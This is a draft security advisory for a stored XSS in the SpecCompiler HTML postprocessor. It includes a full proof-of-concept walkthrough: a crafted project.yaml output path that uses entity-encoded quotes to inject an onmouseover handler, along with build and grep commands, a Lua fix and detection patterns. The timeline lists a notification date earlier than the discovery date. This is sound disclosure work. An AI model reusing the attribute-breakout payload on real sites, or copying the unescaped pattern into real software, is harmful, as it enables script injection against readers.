# Security Advisory — Stored Cross-Site Scripting (XSS) via unescaped section `id` in `index.html` in SpecCompiler

![CWE-79](https://img.shields.io/badge/CWE--79-555555?style=flat-square) ![STORED_XSS](https://img.shields.io/badge/STORED_XSS-orange?style=flat-square) ![Severity Medium](https://img.shields.io/badge/SEVERITY-Medium-orange?style=flat-square&labelColor=555555) ![Status Reported](https://img.shields.io/badge/STATUS-Reported%2012--19--2026-blue?style=flat-square)

> **Publication date:** 12/19/2026
> **Last updated:** 12/19/2026
> **Severity:** Medium
> **CVSS:** 5.0 — `CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`
> **CWE:** CWE-79 — Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')
> **Status:** Draft — reported to the maintainer on 12/19/2026 (awaiting response); CVE request in progress at VulDB
> **Affected versions:** v0.7 and earlier
> **Vendor Resolved new version:** [to be confirmed]

---

## 1. Executive summary

The HTML5 postprocessor wraps each specification's body in a `<section>` element whose `id` attribute is built with `string.format` from `spec_id` (`models/default/html/templates/content.lua:11-18`), without escaping. `spec_id` is derived from the per-spec output filename (`models/default/postprocessors/html5.lua:493-502`, `filename:match("^(.+)%.html$")`), which in turn comes from `outputs[].path` in `project.yaml` or from the Markdown filename. A filename or output path containing a double quote therefore breaks out of the `id="doc-…"` attribute when the bundled `index.html` is assembled, injecting markup or script into the generated web app. Because the payload is written into the shipped site and executes for any reader who opens it, this is a stored XSS. The score stays relatively low (Medium band, AV:L) because the value originates from the local project configuration rather than the network.

A practical note discovered in the lab: `project.yaml` metadata values are parsed as Markdown with **smart typography**, so a literal `"` is converted to a curly quote (`”`) and does **not** break the attribute. The attacker must encode the straight quote — `&#34;`, `&quot;`, or `\"` — which the Markdown reader decodes back to `"`.

## 2. Affected products

- **Product:** SpecCompiler (SpecIR)
- **Analyzed version:** commit `5a3129f04436922bed55624963f3fdf6e1f86afa` (main, 2026-10-21)
- **Affected versions:** **v0.7 and earlier.** The same `content.lua` / `html5.lua` code is present in v0.7.
- **Vendor repository:** https://github.com/SpecIR/SpecCompiler
- **Component:** `models/default/html/templates/content.lua` (`render_section`), fed by `models/default/postprocessors/html5.lua` (per-spec output filename → `spec_id`)
- **Access vector:** local build — the value is taken from the project's output filenames/configuration at build time, then served in the generated HTML/web app opened by a victim
- **Unaffected:** not assessed

## 3. Vulnerability description

When building the single-page HTML web app, `html5.lua` iterates the per-spec HTML files and derives `spec_id` by stripping the `.html` extension from the filename. Each body is then passed to `content_tpl.render_section`, which formats the wrapper as `'<section id="doc-%s" class="doc-section%s">%s</section>'` with `spec_id` inserted directly. No escaping or normalization is applied. If the filename (that is, `outputs[].path` in `project.yaml`, or the Markdown filename used to derive it) contains a **straight** double quote, the value terminates the `id` attribute early and the remaining characters are parsed as new markup inside the generated page. The bundled `index.html` is then distributed, so the injected markup/script executes for any reader who opens the generated site.

Because `project.yaml` is parsed as Markdown (with smart typography), a literal `"` becomes a curly quote and does not break out; the straight quote must be provided via an HTML entity (`&#34;`, `&quot;`) or a backslash escape (`\"`). (Verified in the lab: `pandoc -f commonmark_x -t html` turns a straight `"` into `“`.)

This is the same class of defect as advisories `06` (caption), `07` (label/anchor) and `08` (raw HTML) — unescaped text in the generated HTML — and for a CNA submission is a good candidate to be listed as a vector of a consolidated "stored XSS in generated HTML output" report. Note one difference in the **input vector**: here the tainted value comes from the project **configuration** (`outputs[].path` → output filename), the same `project.yaml` path surface as advisory `05`, rather than from the document body. That is why the score uses `AV:L` (and sits at the low end of Medium) — it depends on compiling an untrusted `project.yaml`.

### Required conditions

- **Authentication:** none for the victim viewing the generated site.
- **Privilege:** none.
- **Access vector:** local build — the untrusted project configuration (output filename) is supplied to the victim who runs `specc build`; the resulting site is then opened by a victim.
- **User interaction:** required — the victim must build the project and open the generated `index.html`.
- **Configuration:** an HTML output (default) whose per-spec output filename (from `outputs[].path`) encodes a straight double quote.

## 4. Impact

### Impact on confidentiality

Low. Script running in the victim's browser can read data accessible to the generated page and its origin.

### Impact on integrity

Low. Script can modify the page content presented to the victim.

### Impact on availability

None directly.

The scope is changed (`S:C`) because script executes in the victim's browser context (the documentation site's origin) rather than in the build environment.

## 5. Classification

### CVSS

- **CVSS 3.1:** 5.0 — `CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`
  - `AV:L` — the payload is supplied through the local project's output filenames/configuration.
  - `AC:L` — a crafted output filename is sufficient (with the entity encoding of the quote).
  - `PR:N` — no privileges.
  - `UI:R` — the victim must open the generated site.
  - `S:C` — script executes in the victim's browser context.
  - `C:L/I:L/A:N` — limited confidentiality and integrity impact, no direct availability impact.
- **CVSS 4.0:** to be confirmed.

### CWE

- CWE-79 — Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')

### CAPEC

- CAPEC-592 — Stored XSS

## 6. Exploitation scenario

1. The attacker prepares a project whose `project.yaml` sets an output filename that decodes to a straight double quote plus a payload, for example `path: 'www/x&#34; onmouseover=&#34;alert(1)&#34; x=&#34;.html'`.
2. The project is delivered to a victim who builds it with `specc build`.
3. During the HTML5 postprocessing step, the filename (now `x" onmouseover="alert(1)" x=".html`) is reduced to the `spec_id` `x" onmouseover="alert(1)" x="` and inserted, unescaped, into the `id="doc-…"` attribute.
4. The payload breaks out of the attribute in the bundled `build/www/index.html`.
5. The victim (or any reader of the generated documentation) opens the site; the injected handler is attached to the `<section>` that wraps the document body, so interacting with the document triggers it.

## 7. Technical evidence

### Affected component (file:line)

- `models/default/html/templates/content.lua:11-18` (`render_section`) — `id="doc-%s"` built with `string.format`, no escaping.
- `models/default/postprocessors/html5.lua:493-502` — `spec_id` derived from the per-spec output filename (`filename:match("^(.+)%.html$")`).

### Vulnerable code

`models/default/html/templates/content.lua:11-18` at commit `5a3129f0`:

```lua
function M.render_section(spec_id, body_html, is_first)
    return string.format(
        '<section id="doc-%s" class="doc-section%s">%s</section>',
        spec_id,
        is_first and " active" or "",
        body_html
    )
end
```

`models/default/postprocessors/html5.lua:493-502`:

```lua
	    for _, path in ipairs(all_paths) do
	        local filename = path:match("([^/]+)$")
	        local spec_id = filename:match("^(.+)%.html$")

        if spec_id then
            local body = extract_body_content(path)
            if body then
                doc_sections[#doc_sections + 1] = content_tpl.render_section(
                    spec_id, body, is_first
                )
                is_first = false
```

Attacker-controlled configuration (the `&#34;` decodes to a straight `"`):

```yaml
outputs:
  - format: html5
    path: 'www/x&#34; onmouseover=&#34;alert(1)&#34; x=&#34;.html'
```

> Why the entity: a literal `"` in the YAML value is parsed as Markdown and smart-quoted to `”`, which does not delimit an HTML attribute. `&#34;`, `&quot;`, and `\"` are decoded back to a straight `"`.

### Observed result

The build wrote a file literally named `x" onmouseover="alert(1)" x=".html`, and the generated `index.html` contains the broken section wrapper with the injected handler:

```text
INFO  Generated html5: build/www/x" onmouseover="alert(1)" x=".html
...
<section id="doc-x" onmouseover="alert(1)" x="" class="doc-section active">
index.html tem onmouseover: 1
```

Opening the bundled web app and hovering the document body executes the handler.

### Screenshots

The screenshots below are produced by the manual walkthrough in section 8 (see the step mapping there).

<table>
  <tr>
    <td><img src="images/poc-11-section-id-config.png" alt="crafted output filename in project.yaml" width="320"></td>
    <td><img src="images/poc-11-section-id-breakout.png" alt="section id breakout executing in the browser (manual open)" width="320"></td>
    <td><img src="images/poc-11-section-id-breakout-script-poc.png" alt="section id breakout executing when opened by the packaged poc.sh runner" width="320"></td>
  </tr>
  <tr>
    <td align="center">Crafted <code>outputs[].path</code> filename (<code>&#34;</code>) (step 1)</td>
    <td align="center">Breakout executes in the browser (steps 2–4, manual)</td>
    <td align="center">Same execution via the packaged <code>poc.sh</code> run (step 4, script)</td>
  </tr>
</table>

## 8. Proof of concept — manual walkthrough

This section is written to be executed **by hand**, one step at a time, so each step can be captured in a screenshot. Run everything in an isolated test machine or container.

> Before you start: this is a Linux/macOS `bash` walkthrough. After each step there is an **Expected result** block — that is the moment to take the corresponding screenshot.
>
> Use `&#34;` (or `&quot;` / `\"`) for the quote. A literal `"` is smart-quoted by Pandoc and will not break out.

**Screenshot map**

| Screenshot file | Produced by |
|---|---|
| `images/poc-11-section-id-config.png` | Step 1 (the crafted output path in `project.yaml`) |
| `images/poc-11-section-id-breakout.png` | Steps 2–4 (the broken `<section id="doc-…">` and the handler firing in the browser, opened manually) |
| `images/poc-11-section-id-breakout-script-poc.png` | Step 4 via the packaged `poc.sh` (the runner opens the page; the handler fires) |

A packaged runner (`poc.sh`) performs all of the steps below (use `NO_OPEN=1` to skip opening the browser).

### Step 0 — Tools and environment

```bash
pandoc --version | head -1

export SPECCOMPILER_HOME="$HOME/SpecCompiler"
export VENDOR="$HOME/specc-vendor"
export SPECCOMPILER_DIST="$VENDOR"
export LUA_PATH="$SPECCOMPILER_HOME/src/?.lua;$SPECCOMPILER_HOME/src/?/init.lua;$SPECCOMPILER_HOME/?.lua;$SPECCOMPILER_HOME/?/init.lua;$VENDOR/?.lua;$VENDOR/?/init.lua;$VENDOR/slaxml/?.lua;;"
export LUA_CPATH="$VENDOR/?.so;$VENDOR/?/?.so;;"
git -C "$SPECCOMPILER_HOME" rev-parse HEAD
```

**Expected result:** the Pandoc version and the commit:
```text
5a3129f04436922bed55624963f3fdf6e1f86afa
```

### Step 1 — Project with a malicious output filename

```bash
W="$HOME/xss-sectionid-poc"; rm -rf "$W"; mkdir -p "$W/proj"; cd "$W/proj"

cat > project.yaml <<'YAML'
project:
  code: XSS
  name: stored XSS PoC (section id)
template: default
output_dir: build/
doc_files: [doc.md]
outputs:
  - format: html5
    path: 'www/x&#34; onmouseover=&#34;alert(1)&#34; x=&#34;.html'
html5:
  standalone: true
YAML

printf '# Section id XSS\n\nTexto de exemplo.\n' > doc.md

cat project.yaml
```

**Expected result:** `project.yaml` with `path: 'www/x&#34; onmouseover=&#34;alert(1)&#34; x=&#34;.html'`.

> **Screenshot 1 (`images/poc-11-section-id-config.png`):** the `project.yaml` with the `&#34;` in `outputs[].path`.

### Step 2 — Run the build

```bash
cd "$W/proj"
pandoc --from markdown --to json \
  --lua-filter "$SPECCOMPILER_HOME/src/filter.lua" \
  --metadata-file project.yaml project.yaml -o /dev/null
```

**Expected result (excerpt):**
```text
INFO  Generated html5: build/www/x" onmouseover="alert(1)" x=".html
INFO  [HTML-POST] Generated web app: build/www/index.html
```

(The `&#34;` decoded to a straight quote in the file name.)

### Step 3 — Evidence: the section `id` broke out

```bash
grep -oE '<section id="doc-[^>]*>' build/www/index.html | head -1
grep -c 'onmouseover="alert(1)"' build/www/index.html
```

**Expected result:**
```text
<section id="doc-x" onmouseover="alert(1)" x="" class="doc-section active">
1
```

> **Screenshot 2 (`images/poc-11-section-id-breakout.png`):** the `<section id="doc-x" onmouseover=…>` in `index.html`.

### Step 4 — Execute in the browser

```bash
firefox "$W/proj/build/www/index.html" &
# or: chromium ... / python3 -m http.server 8000 (http://localhost:8000/index.html)
```

**Expected result:** hovering the document area (the active `<section>`) fires `alert(1)`.

> **Screenshot 2 (`images/poc-11-section-id-breakout.png`):** the browser showing `alert(1)` on hover (opened manually).
>
> **Screenshot 3 (`images/poc-11-section-id-breakout-script-poc.png`):** the same `alert(1)` when the page is opened by the packaged `poc.sh` runner.

### Step 5 — Verify the fix (optional)

```bash
lua5.4 - <<'LUA'
local function esc(s)
  return (tostring(s or ""):gsub("[&<>\"]", { ["&"]="&amp;", ["<"]="&lt;", [">"]="&gt;", ['"']="&quot;" }))
end
local id = [[x" onmouseover="alert(1)" x="]]
local vuln  = string.format('<section id="doc-%s" class="doc-section">', id)
local fixed = string.format('<section id="doc-%s" class="doc-section">', esc(id))
print("vuln : "..vuln)
print("fixed: "..fixed)
print((fixed:find("onmouseover") and fixed:find("&quot;")) and "[PASS] id escapado (sem breakout)" or "[?]")
LUA
```

**Expected result:**
```text
vuln : <section id="doc-x" onmouseover="alert(1)" x="" class="doc-section">
fixed: <section id="doc-x&quot; onmouseover=&quot;alert(1)&quot; x=&quot;" class="doc-section">
[PASS] id escapado (sem breakout)
```

### Step 6 — Cleanup

```bash
rm -rf "$HOME/xss-sectionid-poc"
```

**Expected result:** no output.

### Notes and limitations

- The payload comes from the project configuration (output filename), so exploitation requires the victim to build the untrusted project; the value then ships inside `index.html`.
- A literal `"` in `project.yaml` is smart-quoted by Pandoc; use `&#34;`/`&quot;`/`\"`.
- The injected handler is attached to the `<section>` that wraps the document body, so hovering anywhere in the document triggers it.
- Do not run this against systems you do not own or are not authorized to test.

## 9. Reproduction steps (summary)

1. Create a project with `project.yaml` (default template, HTML output) whose `outputs[].path` encodes a straight quote followed by an HTML/JS payload.
2. Run the build (or `poc.sh`).
3. Inspect `build/www/index.html` for the broken `<section id="doc-…">` attribute.
4. Open the generated page/web app and observe the injected handler executing.

## 10. Mitigation

- Escape (`&`, `<`, `>`, `"`) or slugify `spec_id` before inserting it into the `id` attribute.
- Restrict `spec_id` to a safe character set, since it is only used as an element identifier.
- Prefer constructing markup through templating that escapes attribute values, rather than `string.format` concatenation.
- Add a regression test that feeds a filename containing a quote and asserts the attribute is escaped.

## 11. Fix

Recommended change: escape the attribute value before formatting the section wrapper.

```lua
local function escape_attr(s)
    return (tostring(s or ""):gsub("[&<>\"]", {
        ["&"] = "&amp;", ["<"] = "&lt;", [">"] = "&gt;", ['"'] = "&quot;",
    }))
end

function M.render_section(spec_id, body_html, is_first)
    return string.format(
        '<section id="doc-%s" class="doc-section%s">%s</section>',
        escape_attr(spec_id),
        is_first and " active" or "",
        body_html
    )
end
```

### Implemented change

[to be completed]

## 12. Detection and indicators

- Output filenames / `outputs[].path` values containing `"`, `<`, `>`, or the entities `&#34;`/`&quot;`.
- Generated `index.html` containing an early-terminated `<section id="doc-…"` attribute followed by unexpected markup.
- `<script>` or `on*=` text appearing immediately after a `doc-` section id in the bundled page.

### Example log search

```bash
# Flag suspicious output filenames in project configuration
grep -rnE 'path:.*(["<>]|&#34;|&quot;)' --include=project.yaml . 2>/dev/null
# Flag injected markup around the section wrapper in the generated page
grep -rnE 'id="doc-[^"]*"[^>]*<script|id="doc-[^"]*"[^>]*on[a-z]+=' build/www 2>/dev/null
```

## 13. Disclosure timeline

| Date | Event |
|------|-------|
| 12/19/2026 | Vulnerability identified and reproduced in an isolated lab |
| 12/18/2026 | First notification sent to the maintainer |
| [DD/MM/YYYY] | Acknowledgement received |
| [DD/MM/YYYY] | Vulnerability validated |
| [DD/MM/YYYY] | CVE requested |
| [DD/MM/YYYY] | Fix available |
| [DD/MM/YYYY] | Advisory published |
| [DD/MM/YYYY] | Last update |

## 14. Vendor communication

- **Vendor:** SpecCompiler (SpecIR)
- **Channel used:** [to be completed]
- **Date of first notification:** 12/19/2026
- **Response status:** [to be completed]
- **Vendor position:** [to be completed]

## 15. Credits

The vulnerability was identified and reported by:

| Role | Name |
|------|------|
| Researcher (discovery and report) | Marcus Santos (M4r7vini) |

## 16. References

- CWE-79 — Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting'): https://cwe.mitre.org/data/definitions/79.html
- CAPEC-592 — Stored XSS: https://capec.mitre.org/data/definitions/592.html
- Vendor repository: https://github.com/SpecIR/SpecCompiler

## 17. Revision history

| Version | Date | Description |
|---------|------|-------------|
| 1.0 | 12/19/2026 | Initial publication |

## 18. Legal notice

This advisory is published for educational, defensive, and security-improvement purposes.

The information presented was obtained in an authorized environment and disclosed responsibly or in a coordinated manner. The author does not encourage the use of this information for unauthorized access, service disruption, privacy violations, or any illegal activity.

Use of the information in this document is the sole responsibility of the reader.

## 19. Contact

- Email: marcus.vini.gyn@gmail.com
